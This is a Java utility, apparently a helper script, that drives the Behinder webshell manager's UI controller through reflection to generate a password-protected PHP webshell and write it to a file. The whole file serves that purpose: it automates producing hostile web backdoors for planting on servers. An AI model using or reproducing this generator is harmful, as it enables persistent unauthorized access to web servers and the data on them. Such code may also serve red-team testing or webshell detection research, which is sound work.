import javafx.application.Platform;
import javafx.fxml.FXMLLoader;
import javafx.scene.Parent;
import javafx.scene.control.ComboBox;
import javafx.scene.control.TextArea;
import javafx.scene.control.TextField;
import net.rebeyond.behinder.ui.controller.FreeShellPaneController;
import java.lang.reflect.Field;
import java.nio.file.*;

/** 生成自定义密码壳（走真实生成器逻辑）
 *  用法: GenCustom <password> <out.php> [execIdx=1 临时文件] */
public class GenCustom {
    static Field f(String n) throws Exception {
        Field fl = FreeShellPaneController.class.getDeclaredField(n);
        fl.setAccessible(true);
        return fl;
    }

    @SuppressWarnings("unchecked")
    public static void main(String[] a) throws Exception {
        Platform.startup(() -> {});
        final Throwable[] err = {null};
        Platform.runLater(() -> {
            try {
                FXMLLoader loader = new FXMLLoader(GenCustom.class.getResource("/net/rebeyond/behinder/ui/FreeShellPane.fxml"));
                loader.load();
                FreeShellPaneController c = loader.getController();
                ((TextField) f("phpPassTxt").get(c)).setText(a[0]);
                int exec = a.length > 2 ? Integer.parseInt(a[2]) : 1;
                ((ComboBox<String>) f("phpExecCmb").get(c)).getSelectionModel().select(exec);
                c.genPhpShell();
                String code = ((TextArea) f("phpResultTxt").get(c)).getText();
                Files.write(Paths.get(a[1]), code.getBytes("UTF-8"));
                System.out.println("OK " + a[1] + " len=" + code.length());
            } catch (Throwable t) { err[0] = t; t.printStackTrace(System.out); }
        });
        Thread.sleep(5000);
        System.out.println("DONE err=" + (err[0] != null));
        Platform.exit();
    }
}
